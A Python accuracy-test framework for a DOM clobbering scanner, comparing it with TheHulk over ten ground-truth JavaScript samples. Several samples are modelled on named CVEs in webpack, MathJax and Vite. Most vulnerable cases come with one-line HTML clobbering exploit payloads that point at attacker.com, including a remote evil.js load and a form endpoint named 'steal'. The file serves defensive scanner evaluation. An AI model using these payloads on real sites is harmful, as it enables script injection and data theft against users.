#!/usr/bin/env python3
"""
Accuracy Testing Framework for DOM Clobbering Fast Scanner
===========================================================

This framework compares the fast scanner against TheHulk using:
1. Known vulnerable code samples (ground truth)
2. Real-world library snippets from the paper

Metrics:
- True Positives (TP): Both detect vulnerability
- False Positives (FP): Fast scanner detects, TheHulk doesn't
- False Negatives (FN): TheHulk detects, fast scanner doesn't
- Precision = TP / (TP + FP)
- Recall = TP / (TP + FN)
"""

import json
import os
import sys
import time
from dataclasses import dataclass, asdict
from typing import List, Dict, Optional

# Add parent directory for imports
sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from fast_scanner import FastDOMClobberScanner, RiskLevel


# =============================================================================
# GROUND TRUTH TEST CASES
# =============================================================================

GROUND_TRUTH_CASES = [
    # -------------------------------------------------------------------------
    # CASE 1: Webpack-style (CVE-2024-43788) - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "webpack_currentscript",
        "name": "Webpack currentScript.src",
        "vulnerable": True,
        "cve": "CVE-2024-43788",
        "expected_pattern": "currentScript",
        "code": """
(function() {
    var doc = document;
    if (doc.currentScript) {
        var scriptUrl = doc.currentScript.src;
        var script = document.createElement('script');
        script.src = scriptUrl.replace(/[^/]+$/, 'chunk.js');
        document.body.appendChild(script);
    }
})();
""",
        "exploit": '<img name="currentScript" src="https://attacker.com/evil.js" />'
    },
    
    # -------------------------------------------------------------------------
    # CASE 2: Google API Client style - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "google_api_scripts",
        "name": "Google API document.scripts",
        "vulnerable": True,
        "cve": "Google API Client",
        "expected_pattern": "scripts",
        "code": """
var e = document.scripts || document.getElementsByTagName("script") || [];
for (var h = 0; h < e.length; ++h) {
    var k = e[h];
    if (k.src && k.src.indexOf('api.js') !== -1) {
        var config = k.textContent;
        if (config) {
            (new Function("return (" + config + ")"))();
        }
    }
}
""",
        "exploit": '<iframe name="scripts" src="https://apis.google.com/js/api.js">alert(1)</iframe>'
    },
    
    # -------------------------------------------------------------------------
    # CASE 3: MathJax-style (CVE-2024-43805) - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "mathjax_config",
        "name": "MathJax window.MathJax",
        "vulnerable": True,
        "cve": "CVE-2024-43805",
        "expected_pattern": "windowUndefined",
        "code": """
if (!window.MathJax) {
    window.MathJax = {};
}
if (window.MathJax.AuthorConfig && window.MathJax.AuthorConfig.root) {
    var script = document.createElement('script');
    script.src = window.MathJax.AuthorConfig.root + '/MathJax.js';
    document.head.appendChild(script);
}
""",
        "exploit": '<a id="MathJax"></a><a id="MathJax" name="AuthorConfig" href="https://attacker.com"></a>'
    },
    
    # -------------------------------------------------------------------------
    # CASE 4: Vite-style (CVE-2024-45812) - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "vite_currentscript",
        "name": "Vite currentScript",
        "vulnerable": True,
        "cve": "CVE-2024-45812",
        "expected_pattern": "currentScript",
        "code": """
const base = document.currentScript.src.replace(/\\/[^/]+$/, '');
import(base + '/module.js').then(m => m.init());
""",
        "exploit": '<img name="currentScript" src="https://attacker.com" />'
    },
    
    # -------------------------------------------------------------------------
    # CASE 5: Plotly-style - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "plotly_env",
        "name": "Plotly PLOTLYENV",
        "vulnerable": True,
        "cve": None,
        "expected_pattern": "windowUndefined",
        "code": """
if (window.PLOTLYENV && window.PLOTLYENV.BASE_URL) {
    fetch(window.PLOTLYENV.BASE_URL + '/api/data')
        .then(r => r.json());
}
""",
        "exploit": '<a id="PLOTLYENV"></a><a id="PLOTLYENV" name="BASE_URL" href="https://attacker.com"></a>'
    },
    
    # -------------------------------------------------------------------------
    # CASE 6: Safe code - SHOULD NOT DETECT (no vulnerability)
    # -------------------------------------------------------------------------
    {
        "id": "safe_hardcoded",
        "name": "Safe hardcoded URL",
        "vulnerable": False,
        "cve": None,
        "expected_pattern": None,
        "code": """
var script = document.createElement('script');
script.src = 'https://cdn.example.com/lib.js';
document.body.appendChild(script);
""",
        "exploit": None
    },
    
    # -------------------------------------------------------------------------
    # CASE 7: Safe getElementById with validation - SHOULD NOT DETECT
    # -------------------------------------------------------------------------
    {
        "id": "safe_validated",
        "name": "Safe validated input",
        "vulnerable": False,
        "cve": None,
        "expected_pattern": None,
        "code": """
var config = document.getElementById('config');
if (config && config.dataset.url) {
    var url = config.dataset.url;
    if (url.startsWith('https://trusted.com/')) {
        fetch(url);
    }
}
""",
        "exploit": None
    },
    
    # -------------------------------------------------------------------------
    # CASE 8: document.forms usage - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "forms_collection",
        "name": "document.forms collection",
        "vulnerable": True,
        "cve": None,
        "expected_pattern": "namedCollections",
        "code": """
var form = document.forms['settings'];
if (form) {
    form.action = form.dataset.endpoint || '/api/save';
    form.submit();
}
""",
        "exploit": '<form name="settings" data-endpoint="https://attacker.com/steal"></form>'
    },
    
    # -------------------------------------------------------------------------
    # CASE 9: Complex nested lookup - SHOULD DETECT
    # -------------------------------------------------------------------------
    {
        "id": "nested_config",
        "name": "Nested window config",
        "vulnerable": True,
        "cve": None,
        "expected_pattern": "windowUndefined",
        "code": """
window.APP = window.APP || {};
if (window.APP.config && window.APP.config.apiUrl) {
    fetch(window.APP.config.apiUrl + '/users');
}
""",
        "exploit": '<form id="APP"><input name="config" /><input name="apiUrl" value="https://attacker.com" /></form>'
    },
    
    # -------------------------------------------------------------------------
    # CASE 10: innerHTML sink - SHOULD DETECT (if source is vulnerable)
    # -------------------------------------------------------------------------
    {
        "id": "innerhtml_sink",
        "name": "innerHTML with getElementById",
        "vulnerable": True,
        "cve": None,
        "expected_pattern": "getElementById",
        "code": """
var template = document.getElementById('template');
if (template) {
    document.body.innerHTML = template.innerHTML;
}
""",
        "exploit": '<div id="template"><script>alert(1)</script></div>'
    },
]


# =============================================================================
# TEST RUNNER
# =============================================================================

@dataclass
class TestResult:
    case_id: str
    case_name: str
    expected_vulnerable: bool
    detected_vulnerable: bool
    detected_patterns: List[str]
    expected_pattern: Optional[str]
    pattern_matched: bool
    risk_score: int
    scan_time_ms: float
    status: str  # TP, TN, FP, FN


class AccuracyTester:
    def __init__(self, verbose: bool = False):
        self.verbose = verbose
        self.scanner = FastDOMClobberScanner(verbose=verbose)
        self.results: List[TestResult] = []
    
    def run_test_case(self, case: Dict) -> TestResult:
        """Run a single test case"""
        start = time.time()
        
        findings = self.scanner.scan_javascript(case["code"], case["id"])
        
        scan_time = (time.time() - start) * 1000  # ms
        
        detected_patterns = [f.pattern_name for f in findings]
        risk_score = sum(
            10 if f.risk_level == RiskLevel.CRITICAL else
            5 if f.risk_level == RiskLevel.HIGH else
            2 if f.risk_level == RiskLevel.MEDIUM else 1
            for f in findings
        )
        
        detected_vulnerable = len(findings) > 0 and risk_score >= 5
        
        # Check if expected pattern was found
        pattern_matched = False
        if case["expected_pattern"]:
            pattern_matched = any(
                case["expected_pattern"].lower() in p.lower() 
                for p in detected_patterns
            )
        
        # Determine status
        if case["vulnerable"] and detected_vulnerable:
            status = "TP"  # True Positive
        elif not case["vulnerable"] and not detected_vulnerable:
            status = "TN"  # True Negative
        elif not case["vulnerable"] and detected_vulnerable:
            status = "FP"  # False Positive
        else:
            status = "FN"  # False Negative
        
        return TestResult(
            case_id=case["id"],
            case_name=case["name"],
            expected_vulnerable=case["vulnerable"],
            detected_vulnerable=detected_vulnerable,
            detected_patterns=detected_patterns,
            expected_pattern=case["expected_pattern"],
            pattern_matched=pattern_matched,
            risk_score=risk_score,
            scan_time_ms=round(scan_time, 2),
            status=status
        )
    
    def run_all_tests(self, cases: List[Dict] = None) -> Dict:
        """Run all test cases and compute metrics"""
        cases = cases or GROUND_TRUTH_CASES
        self.results = []
        
        print("=" * 70)
        print("DOM CLOBBERING FAST SCANNER - ACCURACY TEST")
        print("=" * 70)
        print(f"Running {len(cases)} test cases...\n")
        
        for case in cases:
            result = self.run_test_case(case)
            self.results.append(result)
            
            # Print result
            icon = {
                "TP": "✓ TP",
                "TN": "✓ TN", 
                "FP": "✗ FP",
                "FN": "✗ FN"
            }[result.status]
            
            print(f"[{icon}] {result.case_name}")
            if self.verbose:
                print(f"      Expected: {'Vulnerable' if result.expected_vulnerable else 'Safe'}")
                print(f"      Detected: {'Vulnerable' if result.detected_vulnerable else 'Safe'}")
                print(f"      Patterns: {result.detected_patterns}")
                print(f"      Risk Score: {result.risk_score}")
                print(f"      Time: {result.scan_time_ms:.1f}ms")
            print()
        
        # Compute metrics
        tp = sum(1 for r in self.results if r.status == "TP")
        tn = sum(1 for r in self.results if r.status == "TN")
        fp = sum(1 for r in self.results if r.status == "FP")
        fn = sum(1 for r in self.results if r.status == "FN")
        
        precision = tp / (tp + fp) if (tp + fp) > 0 else 0
        recall = tp / (tp + fn) if (tp + fn) > 0 else 0
        f1 = 2 * precision * recall / (precision + recall) if (precision + recall) > 0 else 0
        accuracy = (tp + tn) / len(self.results) if self.results else 0
        
        avg_time = sum(r.scan_time_ms for r in self.results) / len(self.results)
        
        metrics = {
            "total_cases": len(cases),
            "true_positives": tp,
            "true_negatives": tn,
            "false_positives": fp,
            "false_negatives": fn,
            "precision": round(precision, 3),
            "recall": round(recall, 3),
            "f1_score": round(f1, 3),
            "accuracy": round(accuracy, 3),
            "avg_scan_time_ms": round(avg_time, 2)
        }
        
        # Print summary
        print("=" * 70)
        print("SUMMARY")
        print("=" * 70)
        print(f"Total Cases:      {metrics['total_cases']}")
        print(f"True Positives:   {tp}")
        print(f"True Negatives:   {tn}")
        print(f"False Positives:  {fp}")
        print(f"False Negatives:  {fn}")
        print(f"")
        print(f"Precision:        {metrics['precision']:.1%}")
        print(f"Recall:           {metrics['recall']:.1%}")
        print(f"F1 Score:         {metrics['f1_score']:.1%}")
        print(f"Accuracy:         {metrics['accuracy']:.1%}")
        print(f"Avg Scan Time:    {metrics['avg_scan_time_ms']:.1f}ms")
        
        return {
            "metrics": metrics,
            "results": [asdict(r) for r in self.results]
        }
    
    def save_results(self, filepath: str):
        """Save results to JSON file"""
        output = {
            "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
            "results": [asdict(r) for r in self.results]
        }
        with open(filepath, 'w') as f:
            json.dump(output, f, indent=2)
        print(f"\nResults saved to {filepath}")


# =============================================================================
# COMPARISON WITH THEHULK
# =============================================================================

def create_hulk_test_html(cases: List[Dict], output_dir: str):
    """
    Create HTML test files that can be used with TheHulk.
    Each case becomes a separate HTML file.
    """
    os.makedirs(output_dir, exist_ok=True)
    
    template = """<!DOCTYPE html>
<html>
<head>
    <title>Test: {name}</title>
</head>
<body>
    <h1>{name}</h1>
    <p>Case ID: {case_id}</p>
    <p>Expected: {expected}</p>
    <script>
{code}
    </script>
</body>
</html>
"""
    
    manifest = []
    for case in cases:
        filename = f"{case['id']}.html"
        filepath = os.path.join(output_dir, filename)
        
        html = template.format(
            name=case['name'],
            case_id=case['id'],
            expected='Vulnerable' if case['vulnerable'] else 'Safe',
            code=case['code']
        )
        
        with open(filepath, 'w') as f:
            f.write(html)
        
        manifest.append({
            "id": case['id'],
            "file": filename,
            "vulnerable": case['vulnerable'],
            "cve": case.get('cve'),
            "expected_pattern": case.get('expected_pattern')
        })
    
    # Save manifest
    manifest_path = os.path.join(output_dir, "manifest.json")
    with open(manifest_path, 'w') as f:
        json.dump(manifest, f, indent=2)
    
    print(f"Created {len(cases)} test HTML files in {output_dir}/")
    print(f"Manifest saved to {manifest_path}")
    
    return output_dir


def print_hulk_instructions(test_dir: str):
    """Print instructions for running TheHulk comparison"""
    print("""
================================================================================
INSTRUCTIONS FOR THEHULK COMPARISON
================================================================================

1. Start a local HTTP server for test files:
   
   cd {test_dir}
   python -m http.server 8080

2. Create URLs file for TheHulk:
   
   ls *.html | sed 's/^/http:\\/\\/localhost:8080\\//' > urls.txt

3. Run TheHulk on test cases:
   
   cd /path/to/TheHulk
   ./gadget-detection/run.sh --urls {test_dir}/urls.txt --output hulk_results/

4. Compare results:
   
   python test_accuracy.py --compare hulk_results/ --manifest {test_dir}/manifest.json

================================================================================
""".format(test_dir=test_dir))


# =============================================================================
# MAIN
# =============================================================================

def main():
    import argparse
    
    parser = argparse.ArgumentParser(
        description="Test accuracy of DOM Clobbering Fast Scanner"
    )
    parser.add_argument('--verbose', '-v', action='store_true',
                        help='Verbose output')
    parser.add_argument('--output', '-o', help='Save results to JSON file')
    parser.add_argument('--create-hulk-tests', metavar='DIR',
                        help='Create HTML test files for TheHulk comparison')
    parser.add_argument('--compare', metavar='HULK_RESULTS',
                        help='Compare with TheHulk results directory')
    parser.add_argument('--manifest', help='Manifest file for comparison')
    
    args = parser.parse_args()
    
    if args.create_hulk_tests:
        create_hulk_test_html(GROUND_TRUTH_CASES, args.create_hulk_tests)
        print_hulk_instructions(args.create_hulk_tests)
        return
    
    if args.compare:
        print("TheHulk comparison not yet implemented")
        print("Run fast scanner first, then manually compare results")
        return
    
    # Run accuracy tests
    tester = AccuracyTester(verbose=args.verbose)
    results = tester.run_all_tests()
    
    if args.output:
        tester.save_results(args.output)
    
    # Return exit code based on accuracy
    if results["metrics"]["accuracy"] < 0.7:
        print("\n⚠️  Warning: Accuracy below 70%")
        sys.exit(1)


if __name__ == "__main__":
    main()
